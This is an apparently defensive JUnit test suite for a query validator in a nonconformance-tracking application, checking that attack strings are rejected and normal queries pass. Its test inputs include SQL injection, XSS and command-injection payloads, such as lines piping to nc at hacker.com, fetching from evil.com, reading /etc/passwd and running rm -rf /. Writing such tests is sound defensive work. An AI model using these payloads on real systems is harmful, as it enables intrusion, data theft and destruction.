package com.tip.security;

import com.tip.dto.NlsQueryRequest;
import com.tip.service.NlsSecurityValidator;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.TestInstance;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.junit.jupiter.params.provider.ValueSource;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.context.ActiveProfiles;

import static org.junit.jupiter.api.Assertions.*;

/**
 * Comprehensive security test suite for NLS functionality
 * Validates all security scenarios and attack vectors
 */
@SpringBootTest
@ActiveProfiles("test")
@TestInstance(TestInstance.Lifecycle.PER_CLASS)
@DisplayName("NLS Security Test Suite")
class SecurityTestSuite {

    @Autowired
    private NlsSecurityValidator securityValidator;

    // SQL Injection Attack Tests
    @ParameterizedTest
    @DisplayName("SQL Injection - Classic Attacks")
    @ValueSource(strings = {
        "'; DROP TABLE users; --",
        "1' OR '1'='1",
        "admin'; DELETE FROM nls_history; --",
        "test' UNION SELECT * FROM sensitive_table --",
        "'; EXEC xp_cmdshell('dir'); --",
        "1'; WAITFOR DELAY '00:00:05'; --",
        "test' AND 1=CONVERT(int, (SELECT @@version)) --",
        "'; INSERT INTO users VALUES ('hacker', 'password'); --",
        "1' OR 1=1 --",
        "' OR 'a'='a",
        "admin'--",
        "admin' #",
        "admin'/*",
        "' OR 1=1#",
        "' OR 1=1--",
        "' OR 1=1/*",
        "') OR '1'='1--",
        "') OR ('1'='1--"
    })
    void sqlInjectionAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "SQL injection attack should be blocked: " + maliciousInput
        );
    }

    @ParameterizedTest
    @DisplayName("SQL Injection - Advanced Techniques")
    @ValueSource(strings = {
        "1' AND (SELECT COUNT(*) FROM users) > 0 --",
        "1' UNION SELECT null, username, password FROM users --",
        "'; DECLARE @cmd VARCHAR(8000); SET @cmd = 'dir'; EXEC(@cmd); --",
        "1'; IF (1=1) WAITFOR DELAY '00:00:05'; --",
        "test' AND ASCII(SUBSTRING((SELECT TOP 1 name FROM sysobjects),1,1)) = 65 --",
        "1' AND (SELECT COUNT(*) FROM information_schema.tables) > 0 --",
        "'; EXEC master..xp_dirtree 'c:\\'; --",
        "1' AND CHAR(124)+CHAR(124) = '||' --",
        "test' AND 1=(SELECT COUNT(*) FROM tabname); --"
    })
    void advancedSqlInjectionAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "Advanced SQL injection should be blocked: " + maliciousInput
        );
    }

    // Cross-Site Scripting (XSS) Tests
    @ParameterizedTest
    @DisplayName("XSS - Script Tag Attacks")
    @ValueSource(strings = {
        "<script>alert('XSS')</script>",
        "<SCRIPT>alert('XSS')</SCRIPT>",
        "<script type='text/javascript'>alert('XSS')</script>",
        "<script>document.location='http://evil.com'</script>",
        "<script>window.open('http://evil.com')</script>",
        "<script src='http://evil.com/malicious.js'></script>",
        "';alert('XSS');//",
        "\";alert('XSS');//",
        "<script>eval('alert(1)')</script>",
        "<script>setTimeout('alert(1)', 1000)</script>"
    })
    void xssScriptAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "XSS script attack should be blocked: " + maliciousInput
        );
    }

    @ParameterizedTest
    @DisplayName("XSS - Event Handler Attacks")
    @ValueSource(strings = {
        "<img onload='alert(1)' src='invalid'>",
        "<img onerror='alert(1)' src='invalid'>",
        "<body onload='alert(1)'>",
        "<div onclick='alert(1)'>Click me</div>",
        "<input onmouseover='alert(1)'>",
        "<a href='javascript:alert(1)'>Click</a>",
        "<iframe onload='alert(1)'></iframe>",
        "<svg onload='alert(1)'></svg>",
        "<details ontoggle='alert(1)'></details>",
        "<marquee onstart='alert(1)'></marquee>"
    })
    void xssEventHandlerAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "XSS event handler attack should be blocked: " + maliciousInput
        );
    }

    @ParameterizedTest
    @DisplayName("XSS - Other HTML Attacks")
    @ValueSource(strings = {
        "<iframe src='javascript:alert(1)'></iframe>",
        "<object data='javascript:alert(1)'></object>",
        "<embed src='javascript:alert(1)'>",
        "<applet code='malicious.class'></applet>",
        "<meta http-equiv='refresh' content='0;url=javascript:alert(1)'>",
        "<link href='javascript:alert(1)'>",
        "<style>body{background:url('javascript:alert(1)')}</style>",
        "<bgsound src='javascript:alert(1)'>",
        "<frameset onload='alert(1)'></frameset>"
    })
    void xssHtmlElementAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "XSS HTML element attack should be blocked: " + maliciousInput
        );
    }

    // Command Injection Tests
    @ParameterizedTest
    @DisplayName("Command Injection Attacks")
    @ValueSource(strings = {
        "test; rm -rf /",
        "query && cat /etc/passwd",
        "input | nc hacker.com 4444",
        "test & powershell -c \"Invoke-WebRequest evil.com\"",
        "query `whoami`",
        "test $(curl evil.com)",
        "input > /dev/null; wget evil.com/backdoor",
        "test < /etc/shadow",
        "query; ls -la",
        "input && dir",
        "test | type c:\\windows\\system32\\drivers\\etc\\hosts",
        "query & echo hacked",
        "input; cat /proc/version",
        "test `id`",
        "query $(uname -a)"
    })
    void commandInjectionAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "Command injection attack should be blocked: " + maliciousInput
        );
    }

    // Encoding Attack Tests
    @ParameterizedTest
    @DisplayName("Encoding - URL Encoded Attacks")
    @ValueSource(strings = {
        "%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
        "%27%3B%20DROP%20TABLE%20users%3B%20--",
        "%22%3E%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
        "%3Ciframe%20src%3D%22javascript%3Aalert%281%29%22%3E%3C%2Fiframe%3E",
        "%26lt%3Bscript%26gt%3Balert%281%29%26lt%3B%2Fscript%26gt%3B"
    })
    void urlEncodedAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "URL encoded attack should be blocked: " + maliciousInput
        );
    }

    @ParameterizedTest
    @DisplayName("Encoding - HTML Entity Attacks")
    @ValueSource(strings = {
        "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
        "&lt;script&gt;alert(1)&lt;/script&gt;",
        "&#60;script&#62;alert(1)&#60;/script&#62;",
        "&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;"
    })
    void htmlEntityAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "HTML entity attack should be blocked: " + maliciousInput
        );
    }

    // Length and Character Attack Tests
    @Test
    @DisplayName("Excessive Length Attack")
    void excessiveLength_ShouldBeBlocked() {
        String longInput = "A".repeat(1000); // Exceeds typical limits
        assertFalse(
            securityValidator.validateQuery(longInput, "NC"),
            "Excessively long input should be blocked"
        );
    }

    @Test
    @DisplayName("Buffer Overflow Attempt")
    void bufferOverflowAttempt_ShouldBeBlocked() {
        String bufferOverflow = "A".repeat(5000);
        assertFalse(
            securityValidator.validateQuery(bufferOverflow, "NC"),
            "Buffer overflow attempt should be blocked"
        );
    }

    @ParameterizedTest
    @DisplayName("Control Character Attacks")
    @ValueSource(strings = {
        "test\u0000query",      // Null byte
        "test\u0001query",      // Start of heading
        "test\u0002query",      // Start of text
        "test\u0008query",      // Backspace
        "test\u007Fquery",      // Delete
        "test\u001Bquery"       // Escape
    })
    void controlCharacterAttacks_ShouldBeBlocked(String maliciousInput) {
        assertFalse(
            securityValidator.validateQuery(maliciousInput, "NC"),
            "Control character attack should be blocked: " + maliciousInput
        );
    }

    // Valid Input Tests (Should Pass)
    @ParameterizedTest
    @DisplayName("Valid Queries - Should Pass")
    @ValueSource(strings = {
        "Show me high priority NCs created last week",
        "Find NCs assigned to john.smith with status NEW",
        "What NCs are there for part number A12345?",
        "Show open NCs with due date in the next 3 days",
        "Find all NCs with traceability information",
        "Show NCs created by inspector jones in the last month",
        "Find closed NCs for supplier ABC Corp",
        "What are the pending NCs for work order WO-12345?",
        "Show NCs with quantity greater than 100",
        "Find NCs that need physical accountability check"
    })
    void validQueries_ShouldPass(String validInput) {
        assertTrue(
            securityValidator.validateQuery(validInput, "NC"),
            "Valid query should pass validation: " + validInput
        );
    }

    // Field Value Security Tests
    @ParameterizedTest
    @DisplayName("Field Value Security")
    @CsvSource({
        "ncNumber, '; DROP TABLE users; --, false",
        "ncStatus, NEW, true",
        "ncPriority, HIGH, true",
        "nc_pn, <script>alert(1)</script>, false",
        "ncSummary, Valid description text, true",
        "ncWhoResp, john.smith, true",
        "ncSupplier, ABC Corp, true"
    })
    void fieldValueSecurity_ShouldValidateCorrectly(String fieldName, String value, boolean shouldPass) {
        boolean result = securityValidator.validateFieldValue(fieldName, value);
        if (shouldPass) {
            assertTrue(result, "Valid field value should pass: " + fieldName + "=" + value);
        } else {
            assertFalse(result, "Invalid field value should fail: " + fieldName + "=" + value);
        }
    }

    // Module Type Security Tests
    @ParameterizedTest
    @DisplayName("Module Type Validation")
    @CsvSource({
        "NC, true",
        "IP, true",
        "DM, true",
        "INVALID, false",
        "nc, false",
        "'', false",
        "NC123, false",
        "X, false"
    })
    void moduleTypeValidation_ShouldValidateCorrectly(String moduleType, boolean shouldPass) {
        boolean result = securityValidator.validateModuleType(moduleType);
        if (shouldPass) {
            assertTrue(result, "Valid module type should pass: " + moduleType);
        } else {
            assertFalse(result, "Invalid module type should fail: " + moduleType);
        }
    }

    // Comprehensive Attack Scenario Tests
    @Test
    @DisplayName("Combined Attack Scenario")
    void combinedAttackScenario_ShouldBeBlocked() {
        String combinedAttack = "'; DROP TABLE users; -- <script>alert('XSS')</script> && rm -rf /";
        
        var report = securityValidator.validateWithDetails(combinedAttack, "NC");
        
        assertFalse(report.isValid(), "Combined attack should be blocked");
        assertTrue(report.hasErrors(), "Should have multiple error types detected");
        assertTrue(report.getErrors().size() > 1, "Should detect multiple attack vectors");
    }

    @Test
    @DisplayName("Data Exfiltration Attempt")
    void dataExfiltrationAttempt_ShouldBeBlocked() {
        String exfiltrationQuery = "'; SELECT * FROM nls_history WHERE user_id = 1; --";
        
        assertFalse(
            securityValidator.validateQuery(exfiltrationQuery, "NC"),
            "Data exfiltration attempt should be blocked"
        );
    }

    @Test
    @DisplayName("Privilege Escalation Attempt")
    void privilegeEscalationAttempt_ShouldBeBlocked() {
        String privilegeEscalation = "'; EXEC sp_addsrvrolemember 'hacker', 'sysadmin'; --";
        
        assertFalse(
            securityValidator.validateQuery(privilegeEscalation, "NC"),
            "Privilege escalation attempt should be blocked"
        );
    }

    @Test
    @DisplayName("Time-Based SQL Injection")
    void timeBasedSqlInjection_ShouldBeBlocked() {
        String timeBasedAttack = "1'; IF (1=1) WAITFOR DELAY '00:00:10'; --";
        
        assertFalse(
            securityValidator.validateQuery(timeBasedAttack, "NC"),
            "Time-based SQL injection should be blocked"
        );
    }

    @Test
    @DisplayName("Blind SQL Injection")
    void blindSqlInjection_ShouldBeBlocked() {
        String blindAttack = "1' AND (SELECT COUNT(*) FROM information_schema.tables) > 0 --";
        
        assertFalse(
            securityValidator.validateQuery(blindAttack, "NC"),
            "Blind SQL injection should be blocked"
        );
    }

    // Performance and DoS Tests
    @Test
    @DisplayName("ReDoS (Regular Expression DoS) Protection")
    void regexDoSProtection_ShouldPreventAttack() {
        // Pattern that could cause catastrophic backtracking
        String redosAttack = "a".repeat(100) + "X";
        
        // Should complete quickly (not hang due to regex processing)
        long startTime = System.currentTimeMillis();
        boolean result = securityValidator.validateQuery(redosAttack, "NC");
        long duration = System.currentTimeMillis() - startTime;
        
        assertTrue(duration < 1000, "Validation should complete quickly (< 1 second)");
    }

    @Test
    @DisplayName("Memory Exhaustion Protection")
    void memoryExhaustionProtection_ShouldLimitInput() {
        String massiveInput = "X".repeat(10000);
        
        assertFalse(
            securityValidator.validateQuery(massiveInput, "NC"),
            "Massive input should be rejected to prevent memory exhaustion"
        );
    }

    // Edge Cases and Boundary Tests
    @Test
    @DisplayName("Empty and Null Input Handling")
    void emptyAndNullInputHandling_ShouldReject() {
        assertFalse(securityValidator.validateQuery(null, "NC"), "Null input should be rejected");
        assertFalse(securityValidator.validateQuery("", "NC"), "Empty input should be rejected");
        assertFalse(securityValidator.validateQuery("   ", "NC"), "Whitespace-only input should be rejected");
    }

    @Test
    @DisplayName("Boundary Length Testing")
    void boundaryLengthTesting_ShouldRespectLimits() {
        // Assuming max length is 500
        String maxLength = "A".repeat(500);
        String overMaxLength = "A".repeat(501);
        
        // These tests depend on the actual configuration
        // Adjust based on your security validator's max length setting
        boolean maxResult = securityValidator.validateQuery(maxLength, "NC");
        boolean overResult = securityValidator.validateQuery(overMaxLength, "NC");
        
        // At least the over-limit should fail
        assertFalse(overResult, "Input exceeding max length should be rejected");
    }
}